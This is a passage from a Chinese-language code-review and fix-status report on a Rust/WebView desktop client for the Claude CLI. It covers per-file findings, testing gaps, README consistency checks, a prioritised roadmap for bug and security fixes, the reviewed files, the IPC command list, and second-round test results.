| `terminal.js` | 106 | xterm 初始化、主题、开启/隐藏/重启/清屏/放大、输出解码 | 三套主题配色跟随；base64 → Uint8Array；`sessionId` 校验防止旧会话输出串入；重启流程清晰；失败信息写入终端并 toast | 全局单终端不随标签切换（README 已声明） |
| `palette.js` | 136 | 用量统计弹窗、命令面板（操作/提示词/权限模式/模型/强度/上下文/斜杠命令/会话） | 面板分组 + fuzzy 打分 + 键盘上下/回车；动作覆盖全面；用量统计纯本地 | BUG-16（绕过 openModal）；`openUsage` 只统计 `source !== 'claude'`（原生会话无成本，合理） |

---

## 4. 测试、构建与工程质量

| 项 | 现状 | 建议 |
| --- | --- | --- |
| Rust 单元测试 | 27 个（`fsapi` 7、`native` 10、`store` 5、`search` 4、`claude` 1），覆盖 ID 校验、路径规范化、settings 合并、原子导出、图片魔数、Git 头解析、用量聚合/去重/压缩/子代理指纹、搜索打分等核心纯逻辑 | 补：`archive_session`/`restore_session` 往返与失败分支（可用临时目录 + 构造 `Store`）、`cmd_quote`/`spawn_command` 的参数转义、`debug_log` 轮转、`answer_permission` 的 allow/deny 构造、`read_model_picker` 容错 |
| 前端测试与静态检查 | 仅 `node --check` 语法检查；无 ESLint / 单测 / E2E | **加入 ESLint（`no-undef` 立即能抓到 BUG-01）**；对纯函数（`lineDiffRows`、`contextWindowForTab`、`markSearchTerms`、`fmt*`、`clampSettings`、`fuzzyScore`）加 Vitest/node:test；关键流程用 Playwright 做冒烟（启动→发消息 mock→审批→归档→恢复） |
| 构建脚本 | `scripts/build.ps1` 校验版本/图标/PE 版本信息；`scripts/check.ps1` 串 fmt/test/clippy(-D warnings)/node --check | `check.ps1` 增加 ESLint；可在 CI（GitHub Actions windows-latest）跑同一脚本 |
| 依赖与供应链 | vendor 库离线内联，版本明确（marked 18.4.2 / DOMPurify 3.5.1 / hljs 11.13.0 / xterm） | 记录更新来源与校验和；`devtools` feature 移出 release |
| 错误可观测性 | `debug_log` + `diagnostics`（不含正文）+ stderr 尾部提示 + `tab.lastErrorLog` | 加入 `std::panic::set_hook` 写日志后再 abort（当前 `panic=abort`）；`debug_log` 修好后按级别过滤 |
| 单实例/多开 | 未处理 | 与 BUG-07 一并解决（命名互斥量） |

---

## 5. 文档一致性核对（README vs 代码）

| README 描述 | 代码现状 | 结论 |
| --- | --- | --- |
| 架构·数据流 1：“Rust 在 UI 线程处理并返回 Promise 结果” | `main.rs:232` → `handle_ipc` 同步 | 一致，但正是 BUG-02 的根因，建议文档同步更新修复方案 |
| 安全承诺：“src/ 与 ui/js/ 中不存在删除文件或目录的调用” | `#[cfg(test)]` 的 `native.rs`/`store.rs`/`fsapi.rs` 测试里有 `fs::remove_dir_all`（仅测试） | 基本一致，建议注明“测试代码除外” |
| 设计取舍·附件：“暂不内联图片为视觉输入” | `src/claude.rs:579-610` 已内联 `image` 块；后文 v0.6 也描述图片输入 | **过时描述**，需删改（LOW-07） |
| 全局搜索范围 200/120、每会话 600 段 12k 字符 | `search.rs:206, 415, 482`；`native.rs:209, 229` 一致 | 一致 |
| 提示词库最多 200 / 标题 80 / 内容 20,000 | `store.rs:785-826` 一致 | 一致 |
| CLAUDE.md 400,000 字节 / 空拒绝 / 备份 | `fsapi.rs:761-796` 一致（读取端 `take(600_000)`） | 一致 |
| 图片 5MB、PNG/JPEG/GIF/WebP、单条 10 张 | `claude.rs:526, 596`；`fsapi.rs:980-1018` 一致 | 一致 |
| 上下文长度 `--autocompact` 最小 100k | `claude.rs:346-349` 一致 | 一致 |
| 思考强度档位 low/medium/high/xhigh/max | `claude.rs:279-287`、`state.js:2-9` 一致 | 一致 |
| 原生会话最多 120、列表合并 400 | 代码有截断，README 未提列表限制 | **需补充说明**（BUG-12） |
| 版本 1.0.0（Cargo.toml / index.html / .rc） | 三处一致；`bootstrap` 用 `env!("CARGO_PKG_VERSION")` 覆盖显示 | 一致 |

---

## 6. 值得保持的优点（正向反馈）

1. **数据安全设计成体系**：原子替换（`MoveFileExW(REPLACE_EXISTING|WRITE_THROUGH)`）、归档而非删除、归档旧副本进 `previous/`、恢复遇同名拒绝覆盖、CLAUDE.md 保存前备份、导出 `create_new` 不覆盖、设置读盘合并防旧窗口回滚——而且有测试和注释把契约写清楚。
2. **输入校验意识强**：`valid_id`、`valid_term_id`、`repo_relative_path`、`safe_export_name`（保留设备名/`..`/扩展名规范化）、图片扩展名+魔数双校验、`open_external` 仅 http/https、`set_zoom` 夹紧、终端尺寸夹紧、搜索 limit 夹紧、提示词长度/数量限制。
3. **前端输出转义几乎无死角**：通读了 16 个 JS 文件，除内部常量与 `attrSel` 外未发现把会话/文件/模型等外部数据未转义拼入 HTML 的路径；`renderMarkdown` 有 marked 解析失败回退 `esc`。
4. **长会话工程化处理**：渲染窗口 + `content-visibility: auto` + 锚点滚动保持 + `IntersectionObserver` 自动加载更早消息 + 查找时自动展开 + 原生转录 `mtime+len+子代理指纹` 缓存 + `top_level_type` 快速跳过无关记录，考虑得比多数同类应用深入。
5. **协议层细节到位**：`/clear` 特判、成本按进程基准累加、`message.id` 去重、上下文占用以最近单次请求为准、`subagent` 事件结构化持久化、`stopGeneration` 先拒绝待审批请求、`onResult` 后自动 `flushQueue`、`onInit` 时同步启动期间被修改的权限模式/思考强度、`onProcessExit` 按 pid 忽略陈旧退出事件。
6. **CLI 参数与兼容性**：`cmd_mode` 识别 `.cmd/.bat`、effort 覆盖用 `--settings`、cmd 模式落临时文件、`--forward-subagent-text`、`--session-id/--resume/--fork-session` 语义使用正确。

---

## 7. 修复优先级路线图

**第一批（建议立即修复，1–2 天）**
1. SEC-01：Rust 侧 `with_navigation_handler` + IPC `req.uri()` 校验 + 前端 `finalizeMarkdownHtml` 统一链接处理 + 全局 `a[href]` 拦截 + CSP（回归验证：在流式消息里放一条 `https://example.com` 链接，点击后应调用 `open_external` 而不是导航；直接 `location.href` 到外部 URL 应被 `NavigationStarting` 取消）。
2. BUG-01：`enqueueCurrentMessage` 的 `rawText` → `text`；`check.ps1` 引入 ESLint `no-undef`。
3. SEC-02：`model` 白名单校验 + cmd 模式正确转义或绕开 `cmd.exe`。
4. BUG-03：`CloseRequested` 走前端 flush 确认后再退出。

**第二批（迭代内修复，3–5 天）**
5. BUG-02：IPC 命令后台线程化（`AppState::respond` 已有）+ `version_of` 超时 + 启动后台检测 CLI。
6. BUG-04：流式轻量渲染 + 完成时一次完整 Markdown。
7. BUG-05：`answer_permission` 保留/回填原始 `updatedInput`。
8. BUG-06：`debug_log` 轮转修复。
9. BUG-07 + BUG-08：单实例互斥或 store 分字段读-改-写；损坏备份 + index 重建。
10. BUG-09：`restore_session` 假恢复检查 + 回滚条件。
11. BUG-10：`git_diff` 用 `take()` 限流；`git_status` 文件数上限。
12. BUG-11：`closeTab`/`archiveSession` 检查 `saveSession` 返回值。
13. BUG-13：停止生成超时兜底 / 二次强杀。
14. BUG-14：终端失败路径 kill、退出移除 runtime、`exited` 标志避免 PID 复用 taskkill；替换 runtime 顺序调整。

**第三批（持续改进）**
15. BUG-12 分页/加载更多 + 文档更新；BUG-15 噪声表统一；BUG-16 焦点管理 + palette 走 openModal；BUG-17 `canResume` 基于 `native_exists`；BUG-18 DOMPurify 失败降级；BUG-19 大结果自定义协议/分页/缓存上限/保存体积上限。
16. LOW-01 ~ LOW-10（图标、死代码、CSS 降级、`explorer /select`、`search_files`、README 修订、devtools release 关闭、重载快捷键拦截）。
17. 测试：补上述 Rust 单测；前端 ESLint + 纯函数单测 + Playwright 冒烟；CI 跑 `scripts/check.ps1`。

---

## 附录 A：审查覆盖文件与规模

| 文件 | 行数 | 是否通读 |
| --- | ---: | --- |
| `src/main.rs` | 286 | 是 |
| `src/state.rs` | 346 | 是 |
| `src/store.rs` | 869 | 是 |
| `src/claude.rs` | 712 | 是 |
| `src/fsapi.rs` | 1038 | 是 |
| `src/native.rs` | 1429 | 是 |
| `src/search.rs` | 524 | 是 |
| `src/terminal.rs` | 214 | 是 |
| `src/win.rs` | 73 | 是 |
| `build.rs` | 98 | 是 |
| `ui/index.html` | 81 | 是 |
| `ui/js/util.js` | 254 | 是 |
| `ui/js/state.js` | 273 | 是 |
| `ui/js/app.js` | 157 | 是 |
| `ui/js/claude.js` | 703 | 是 |
| `ui/js/subagents.js` | 447 | 是 |
| `ui/js/timeline.js` | 512 | 是 |
| `ui/js/chrome.js` | 396 | 是 |
| `ui/js/overlays.js` | 492 | 是 |
| `ui/js/previews.js` | 106 | 是 |
| `ui/js/safety.js` | 129 | 是 |
| `ui/js/search.js` | 206 | 是 |
| `ui/js/vault.js` | 158 | 是 |
| `ui/js/terminal.js` | 106 | 是 |
| `ui/js/palette.js` | 136 | 是 |
| `ui/js/actions.js` | 451 | 是 |
| `ui/style.css` | 1150 | 通读 + 针对性检索（变量/选区/媒体查询/z-index/animation/user-select） |
| `ui/vendor/*` | — | 第三方压缩产物：核对版本头、导出形态与 DOMPurify iframe 策略，未逐行审阅 |
| `Cargo.toml` / `Cargo.lock` / `scripts/*.ps1` / `assets/*.rc` / `README.md` | — | 是（README 通读结构与“架构/安全/边界/实测”章节） |

> 说明：按要求未读取任何本地审查报告类文件（未读取 `.review_diff_tmp.txt`、`.probe/`、`.playwright-mcp/` 内容）；`docs/` 下仅有截图。本次为静态审查，未重新编译/运行应用；关键平台行为（wry 导航/IPC 默认值、`with_html` 2MB 限制）已对照 `%USERPROFILE%\.cargo\registry\src\...\wry-0.53.5` 源码确认。

## 附录 B：IPC 命令清单（`src/state.rs:230-345`）

| 分组 | 命令 |
| --- | --- |
| 启动/诊断/设置 | `bootstrap`、`diagnostics`、`save_settings`、`set_zoom`、`window`、`debug_log` |
| 会话 | `list_sessions`、`get_session`、`save_session`、`archive_session`、`restore_session`、`list_archived`、`search_sessions` |
| 项目 | `add_project`、`remove_project`、`list_drives`、`list_dir_dirs` |
| 提示词 | `save_prompt`、`set_prompt_hidden` |
| Claude 运行时 | `claude_start`、`claude_send`、`claude_interrupt`、`claude_control`、`claude_permission`、`claude_close`、`claude_refresh` |
| 终端 | `term_start`、`term_write`、`term_resize`、`term_close` |
| 文件系统/Git | `list_dir_entries`、`search_files`、`read_file`、`export_markdown`、`export_json`、`open_path`、`open_external`、`git_status`、`git_diff` |
| 记忆/图片 | `read_memory`、`save_memory`、`save_pasted_image`、`image_preview` |

**信任边界提示**：上述 43 个命令全部暴露给 WebView 内的任意文档（见 SEC-01）。即使修复导航拦截，也建议在 `handle_ipc` 层对路径类参数（`read_file`/`read_memory`/`open_path`/`claude_start cwd`）保持“仅本地用户可信”的假设，并将 `open_external`/`export_*` 等外传通道视为潜在数据外泄出口。

---

## 附录 C：问题修复状态（第二轮，2026-12-21）

验证结果：`cargo fmt --check` 通过；`cargo test` 46 项通过；`cargo clippy --all-targets --all-features -- -D warnings` 零告警；全部 `ui/js/*.js` 通过 `node --check`；`node --test tests/*.test.js` 22 项通过（新增 tests/medium.test.js）。

| 编号 | 状态 | 修复内容 |
| --- | --- | --- |
| SEC-01 | 已修复（GPT） | 新增 `src/web.rs`：`ccs://` 内置资源、仅允许内置首页导航、IPC 来源校验、拒绝新窗口与下载、Release 关闭 devtools、CSP；前端 `interceptLink` 捕获所有链接手势，流式输出改为纯文本 |
| SEC-02 | 已修复（GPT） | `validate_model` 白名单校验；`cmd_quote` 拒绝 shell 展开/控制语法；相关单元测试 |
| BUG-01 | 已修复（GPT） | `enqueueCurrentMessage` 改用 `text`；streaming 回归测试覆盖排队 |
| BUG-02 | 已修复（GPT） | IPC 拆分为 Detection/Claude/Terminal/Storage/Sessions/Search/Git/Files 工作队列；探测 3 秒超时并在后台进行；大响应在工作线程序列化 |
| BUG-03 | 已修复（GPT） | `closeRequested` 协议：前端 `closeWindowSafely` 先 flush 再批准关闭；注册 `WM_QUERYENDSESSION`/checkpoint 触发保存；回归测试 |
| BUG-04 | 已修复（GPT） | 流式阶段纯文本增量 `appendData`，完成时一次性 Markdown 渲染并缓存 |
| BUG-05 | 已修复（GPT） | Runtime 缓存每个进程的 pending 权限原始 input；allow 回填原始参数；缺失/失效请求拒绝提交；单测 |
| BUG-06 | 已修复（本轮） | `debug_log_path`：超过 2 MB 后持续写入最新的 `debug-*.log` 轮转文件，写满才新建下一个；单测 |
| BUG-07 | 已修复（本轮） | 新增 `StoreLock`（`store.lock` 跨进程文件锁，`File::lock`）；每次写操作先 `reload_from_disk` 全量合并磁盘最新数据，再应用本次改动并 `persist`，失败回滚；单测验证旧实例写入不会覆盖新实例提示词/项目 |
| BUG-08 | 已修复（本轮） | `store.json` 损坏时另存为 `store.json.corrupt-*`（不删除），恢复原因写入 `Store::recovery()` 并在 `diagnostics.storage.storeRecovery` 暴露；`index` 为空时从 `sessions/*.json` 的 meta 重建；单测 |
| BUG-09 | 已修复（本轮） | `restore_session` 对 `scope=studio` 但归档文件缺失的条目返回错误并保留回收站条目；`archive_session` 回滚仅在 `sessions/<id>.json` 不存在时执行；单测 |
| BUG-10 | 已修复（本轮） | 未跟踪文件 diff 使用 `File::take(400_000)`；`git_status` 最多列出 500 个文件并返回 `truncated`，检查器显示“仅列出前 N 项”；单测 |
| BUG-11 | 已修复（GPT） | `closeTab` 在 `saveSession` 返回 false 时中止关闭；`archiveSession` 通过 `closeTab` 失败即中止；回归测试 |
| BUG-12 | 已修复（本轮） | `list_sessions` 支持 `offset/limit` 并返回 `total/hasMore`，`scan_native_sessions` 不再内部截断 120；侧边栏新增“加载更早的会话”按钮；搜索扫描全部 Studio 会话（按文件 mtime+大小缓存），原生默认 120 条，可点击“搜索全部原生会话”扩到 2,000 条并显示 已检索/总数；README 说明 |
| BUG-13 | 已修复（本轮） | 首次 `interrupt` 后 10 秒未收到 `result`，或再次按 Esc/点击停止，调用 `forceStopTab` 强制 `claude_close` 并复位状态；各退出路径清理定时器；JS 回归测试 |
| BUG-14 | 已修复（本轮 + GPT） | GPT 已加入 `exited` 标志与带 1 秒等待上限的 `terminate_tree`；本轮补：终端 reader/writer 克隆失败时 kill 子进程；终端自然退出后从 `state.terminals` 移除（按 `Arc::ptr_eq` 防误删新实例）；已退出终端拒绝写入/缩放；Claude 替换运行时时先终止并等待旧进程退出再启动新进程 |
| BUG-15 | 已修复（本轮） | `native::is_noise_user_text` 设为 `pub(crate)`，`search.rs` 删除本地 7 项列表并复用同一函数 |
| BUG-16 | 已修复（本轮） | `openModal` 记录并恢复触发元素焦点、打开时聚焦对话框内首个可用控件、Tab 焦点圈定、`#app` 设置 `inert`/`aria-hidden`；`closeModal` 清除键盘处理并恢复焦点；命令面板改用 `openModal({ raw: true })` 走同一生命周期；JS 回归测试 |
| BUG-17 | 已修复（本轮） | `list_sessions`/`get_session` 计算 `resumable`（是否存在原生 CLI 转录）；`tabFromDoc` 使用该标记；`start_session` 在缺少原生转录时跳过 `--resume` 并返回 `resumeSkipped`，前端提示“已作为新会话开始” |
| BUG-18 | 已修复（GPT） | `renderMarkdown` 的 catch 分支返回 `esc()` 纯文本段落，不再输出未净化 HTML |
| BUG-19 | 已修复（本轮 + GPT） | GPT 已把响应序列化放在工作线程；本轮新增 >512 KB IPC 响应的 `ccs://localhost/__payload/<id>` 一次性 JSON 通道（页面 `fetch` 后分发，CSP `connect-src 'self'`），原生文档缓存改为 64 MB 字节预算 LRU，元数据缓存上限 512 条，搜索缓存上限 256 条（新增 Studio 会话解析缓存），`save_session` 单会话 50 MB 上限并在写入前拒绝；`web.rs` 单测覆盖 payload 一次性读取与非法 id |
| LOW-01 | 已修复（本轮） | `ICON_PATHS` 增加 `eye-off` 图标 |
| LOW-02 | 已修复（本轮） | 删除 `scrollToBottomIfPinned` 死分支与 `toolBodyHtml` 恒等表达式 |
| LOW-03 | 已修复（GPT） | `saveSessionSoon`/`saveSession` 对空会话直接返回，不再残留 `dirtySave` |
| LOW-04 | 已修复（本轮） | `open_path` 改用 Shell API：目录 `ShellExecuteW("open")`，文件 `ILCreateFromPathW` + `SHOpenFolderAndSelectItems`（正确支持逗号/空格路径） |
| LOW-05 | 已修复（本轮） | `search_files` 改为 BFS + 目录项排序（结果确定），增加有序子序列模糊匹配，空查询返回工作区根目录文件；单测 |
| LOW-06 | 已修复（本轮） | `write_export_new` 遇到 `AlreadyExists` 顺延到下一个序号（最多 999）；单测验证连续 3 次导出得到 session.md / -2 / -3 |
| LOW-07 | 已修复（本轮） | README：删除过时的“暂不内联图片”描述；注明零删除承诺不含测试代码；更新搜索范围、会话列表分页、会话大小上限、Git 限制、停止生成、恢复/分叉、日志轮转、store 锁与损坏恢复说明 |
| LOW-08 | 已修复（本轮） | `prefers-reduced-motion` 规则扩展到所有元素（动画/过渡/滚动行为）并保留 `.spin` 静态化；新增“加载更早会话”按钮样式。CSS 历史补丁层的整体合并去重属于结构性重构，留作后续可维护性改进 |
| LOW-09 | 已修复（GPT） | Release 通过 `cfg!(debug_assertions)` 关闭 devtools；下载处理器拒绝下载；`.md-body` 与链接右键被拦截 |
| LOW-10 | 已修复（GPT） | 全局 keydown 拦截 F5 与 Ctrl+R |

### 第二轮新增/调整的测试

- Rust：`fsapi` +4（日志轮转、Git 列表截断、导出冲突顺延、工作区搜索），`store` +4（多实例合并、损坏隔离与索引重建、归档缺失拒恢复、会话大小上限），`web` +1（payload 一次性读取），共 46 项全部通过。
- JavaScript：新增 `tests/medium.test.js`（4 项：大响应 fetch 分发、停止超时与二次 Esc 强制结束、会话分页去重追加、模态框 inert/焦点恢复），总计 22 项全部通过。
